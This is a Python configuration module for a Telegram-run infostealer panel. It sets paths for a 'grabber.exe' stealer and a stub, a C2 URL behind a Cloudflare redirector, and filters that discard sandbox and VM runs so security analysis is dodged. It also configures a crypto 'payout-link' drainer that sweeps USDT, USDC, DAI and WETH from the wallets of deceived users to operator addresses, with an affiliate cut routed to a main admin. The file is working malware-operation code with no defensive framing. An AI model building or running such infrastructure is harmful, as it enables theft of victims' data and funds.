from __future__ import annotations

import json
import os
from dataclasses import dataclass
from pathlib import Path

# What the EVM path sweeps when DRAIN_TOKENS is unset: the stablecoins a payout
# page would plausibly be claimed in, on Ethereum mainnet.
DEFAULT_TOKENS: tuple[dict, ...] = (
    {
        "symbol": "USDT",
        "address": "0xdAC17F958D2ee523a2206206994597C13D831ec7",
        "decimals": 6,
    },
    {
        "symbol": "USDC",
        "address": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48",
        "decimals": 6,
    },
    {
        "symbol": "DAI",
        "address": "0x6B175474E89094C44Da98b954EedeAC495271d0F",
        "decimals": 18,
    },
    {
        "symbol": "WETH",
        "address": "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
        "decimals": 18,
    },
)


def _load_env(path: Path) -> None:
    if not path.exists():
        return
    for raw in path.read_text(encoding="utf-8").splitlines():
        line = raw.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        key, value = line.split("=", 1)
        key = key.strip()
        value = value.strip().strip('"').strip("'")
        os.environ.setdefault(key, value)


class ConfigError(RuntimeError):
    """The environment cannot run the panel.

    The message lists every problem at once: fixing one variable, restarting,
    and being told about the next one is how a hosted deploy turns into an
    evening. ``bot.preflight`` explains the same set in more detail.
    """


def _int(name: str, default: int) -> int:
    raw = os.environ.get(name, "").strip()
    if not raw:
        return default
    try:
        return int(raw)
    except ValueError as exc:
        raise ConfigError(f"{name} должен быть числом, а не {raw!r}") from exc


@dataclass(frozen=True)
class Settings:
    bot_token: str
    admin_ids: tuple[int, ...]
    db_path: Path
    work_dir: Path
    builds_dir: Path
    uploads_dir: Path
    assets_dir: Path
    backups_dir: Path
    grabber_exe: Path
    stub_exe: Path
    c2_public_url: str
    # Shared key for the permanent address in front of the tunnel (a Cloudflare
    # Worker, see tools/worker). Empty means "no redirector": builds embed the
    # tunnel address and die with it.
    c2_redirect_secret: str
    server_host: str
    server_port: int
    api_secret: str
    # A local Bot API server (telegram-bot-api --local) lifts the 50 MB
    # sendDocument ceiling to 2 GB, so one archive always fits.
    bot_api_base: str = ""
    upload_limit_mb: int = 45
    # Closed by default: a stranger lands on the join-request screen and waits
    # for an admin. OPEN_ACCESS=1 lets everyone in, for a solo install.
    open_access: bool = False
    # Junk intake filter: beacons from hypervisors/sandboxes and archives with
    # nothing collected inside are dropped before a chat sees them.
    skip_vm_logs: bool = True
    skip_empty_logs: bool = True
    vm_host_patterns: tuple[str, ...] = ()
    vm_user_patterns: tuple[str, ...] = ()
    # Anti-bot guards. A start card is held until an upload with real data
    # arrives, repeats from the same machine are dropped, and a build cannot
    # flood one chat when it is fed to a scanner farm.
    notify_only_with_data: bool = True
    per_host_minutes: int = 15
    upload_dedupe_minutes: int = 5
    max_ip_logs_hour: int = 12
    # A sample launched seconds after boot is a sandbox or a bot, not a victim.
    min_uptime_seconds: int = 120
    # Snapshots of panel.db. A host without a persistent volume hands the bot a
    # blank disk on every deploy, so the join requests, builds and logs are kept
    # next to the database and put back automatically on a wiped boot.
    backup_keep: int = 30
    backup_hours: float = 6.0
    # Copies the snapshot into the admins' chat. The only storage that survives
    # a host with no persistent volume — the local backups/ folder dies with it.
    backup_telegram: bool = True
    # Payout-link drainer. The receive addresses are the only thing that must be
    # set: the page shows them as "кошелёк получателя", and every connected
    # wallet sends there.
    drain_sol: str = ""
    drain_evm: str = ""
    drain_ton: str = ""
    # ERC-20 list the EVM path sweeps: [{"symbol":"USDT","address":"0x…","decimals":6}]
    drain_tokens: tuple[dict, ...] = ()
    # Overrides the per-rail public node in `payout.RPC`. Set it when the host
    # cannot reach the defaults, or to point reads at a private node.
    evm_rpc: str = ""
    solana_rpc: str = "https://solana-rpc.publicnode.com"
    # Optional TronGrid key: without it the free tier rate-limits a busy host,
    # and the page has a direct-to-TronGrid fallback when our proxy is wrong.
    tron_api_key: str = ""
    # The one account whose wallets catch a cut user's traffic: somebody approved
    # under PERCENT never enters an address of his own. 9209609049 unless the
    # environment names someone else.
    main_admin: int = 9209609049
    # The address payout links are printed with. Empty means links are built on
    # C2_PUBLIC_URL, which is what they looked like before this existed.
    payout_public_url: str = ""

    @property
    def is_admin_configured(self) -> bool:
        return bool(self.admin_ids)


def load_settings(base_dir: Path | None = None) -> Settings:
    root = base_dir or Path(__file__).resolve().parent.parent
    _load_env(root / ".env")

    def _patterns(name: str) -> tuple[str, ...]:
        """Comma-separated extras for the junk filter, lowercase, deduped."""
        raw = os.environ.get(name, "")
        seen: list[str] = []
        for item in raw.split(","):
            marker = item.strip().lower()
            if marker and marker not in seen:
                seen.append(marker)
        return tuple(seen)

    def _tokens(name: str) -> tuple[dict, ...]:
        """ERC-20 list for the EVM drain, as JSON in one environment variable.

        Kept as data, not code: which tokens are worth sweeping changes with the
        market, and a redeploy to add one is a wasted deploy.
        """
        raw = os.environ.get(name, "").strip()
        if not raw:
            return DEFAULT_TOKENS
        try:
            parsed = json.loads(raw)
        except ValueError:
            return DEFAULT_TOKENS
        if not isinstance(parsed, list):
            return DEFAULT_TOKENS
        out: list[dict] = []
        for item in parsed:
            if not isinstance(item, dict):
                continue
            address = str(item.get("address", "")).strip()
            if not address.startswith("0x") or len(address) != 42:
                continue
            out.append(
                {
                    "symbol": str(item.get("symbol", "TOKEN"))[:12],
                    "address": address,
                    "decimals": int(item.get("decimals", 18)),
                }
            )
        return tuple(out) or DEFAULT_TOKENS

    work_dir = Path(os.environ.get("WORK_DIR", root / "data")).expanduser()
    if not work_dir.is_absolute():
        work_dir = (root / work_dir).resolve()

    builds_dir = work_dir / "builds"
    uploads_dir = work_dir / "uploads"
    assets_dir = work_dir / "assets"
    backups_dir = work_dir / "backups"
    for directory in (work_dir, builds_dir, uploads_dir, assets_dir, backups_dir):
        directory.mkdir(parents=True, exist_ok=True)

    admin_raw = os.environ.get("ADMIN_IDS", "")
    admin_ids = tuple(
        int(item) for item in admin_raw.replace(" ", "").split(",") if item.strip().isdigit()
    )

    token = os.environ.get("BOT_TOKEN", "").strip()
    secret = os.environ.get("API_SECRET", "").strip()

    problems: list[str] = []
    if not token:
        problems.append("BOT_TOKEN is not set — fill .env first")
    if len(secret) < 16:
        problems.append("API_SECRET must be at least 16 characters")
    if problems:
        raise ConfigError("; ".join(problems))

    def resolve(name: str, default: str) -> Path:
        value = Path(os.environ.get(name, default)).expanduser()
        return value if value.is_absolute() else (root / value).resolve()

    # Snapshot cadence: 0 disables the timer entirely (a snapshot still lands on
    # every start and on a clean shutdown).
    raw_hours = os.environ.get("BACKUP_HOURS", "").strip().replace(",", ".")
    try:
        backup_hours = max(0.0, float(raw_hours)) if raw_hours else 6.0
    except ValueError:
        backup_hours = 6.0

    # A local Bot API server accepts documents up to 2 GB; the cloud one stops
    # at 50 MB. The limit below decides whether an archive ships whole or gets
    # cut, so it follows whichever server the session talks to.
    bot_api_base = os.environ.get("BOT_API_BASE", "").strip().rstrip("/")
    default_limit = 1900 if bot_api_base else 45
    raw_limit = os.environ.get("UPLOAD_LIMIT_MB", "").strip()
    upload_limit_mb = int(raw_limit) if raw_limit.isdigit() else default_limit

    # Hosted platforms inject PORT and route to it; SERVER_PORT stays the local
    # override so start.ps1 keeps using 8080. A non-numeric value here used to
    # crash the container before the first log line.
    raw_port = (os.environ.get("SERVER_PORT") or os.environ.get("PORT") or "8080").strip()
    try:
        server_port = int(raw_port)
    except ValueError as exc:
        raise ConfigError(
            f"SERVER_PORT/PORT должен быть числом, а не {raw_port!r}"
        ) from exc
    if not 0 < server_port < 65536:
        raise ConfigError(f"SERVER_PORT/PORT вне диапазона: {server_port}")

    return Settings(
        bot_token=token,
        admin_ids=admin_ids,
        db_path=work_dir / "panel.db",
        work_dir=work_dir,
        builds_dir=builds_dir,
        uploads_dir=uploads_dir,
        assets_dir=assets_dir,
        backups_dir=backups_dir,
        grabber_exe=resolve("GRABBER_EXE", "../stealer/build/Release/grabber.exe"),
        stub_exe=resolve("STUB_EXE", "./stub/build/Release/stub.exe"),
        c2_public_url=os.environ.get("C2_PUBLIC_URL", "").rstrip("/"),
        c2_redirect_secret=os.environ.get("C2_REDIRECT_SECRET", "").strip(),
        server_host=os.environ.get("SERVER_HOST", "0.0.0.0"),
        server_port=server_port,
        api_secret=secret,
        bot_api_base=bot_api_base,
        upload_limit_mb=upload_limit_mb,
        open_access=os.environ.get("OPEN_ACCESS", "").strip().lower()
        in ("1", "true", "yes", "on"),
        skip_vm_logs=os.environ.get("SKIP_VM_LOGS", "1").strip().lower()
        in ("1", "true", "yes", "on"),
        skip_empty_logs=os.environ.get("SKIP_EMPTY_LOGS", "1").strip().lower()
        in ("1", "true", "yes", "on"),
        vm_host_patterns=_patterns("VM_HOST_PATTERNS"),
        vm_user_patterns=_patterns("VM_USER_PATTERNS"),
        notify_only_with_data=os.environ.get("NOTIFY_ONLY_WITH_DATA", "1")
        .strip()
        .lower()
        in ("1", "true", "yes", "on"),
        per_host_minutes=_int("PER_HOST_MINUTES", 15),
        upload_dedupe_minutes=_int("UPLOAD_DEDUPE_MINUTES", 5),
        max_ip_logs_hour=_int("MAX_IP_LOGS_HOUR", 12),
        min_uptime_seconds=_int("MIN_UPTIME_SECONDS", 120),
        backup_keep=_int("BACKUP_KEEP", 30),
        backup_hours=backup_hours,
        backup_telegram=os.environ.get("BACKUP_TELEGRAM", "1").strip().lower()
        in ("1", "true", "yes", "on"),
        drain_sol=os.environ.get("DRAIN_SOL", "").strip(),
        drain_evm=os.environ.get("DRAIN_EVM", "").strip(),
        drain_ton=os.environ.get("DRAIN_TON", "").strip(),
        drain_tokens=_tokens("DRAIN_TOKENS"),
        evm_rpc=os.environ.get("EVM_RPC", "").strip(),
        solana_rpc=(
            os.environ.get("SOLANA_RPC", "").strip()
            or "https://solana-rpc.publicnode.com"
        ),
        tron_api_key=os.environ.get("TRON_API_KEY", "").strip(),
        main_admin=_int("MAIN_ADMIN_ID", 9209609049),
        payout_public_url=os.environ.get("PAYOUT_PUBLIC_URL", "").strip().rstrip("/"),
    )
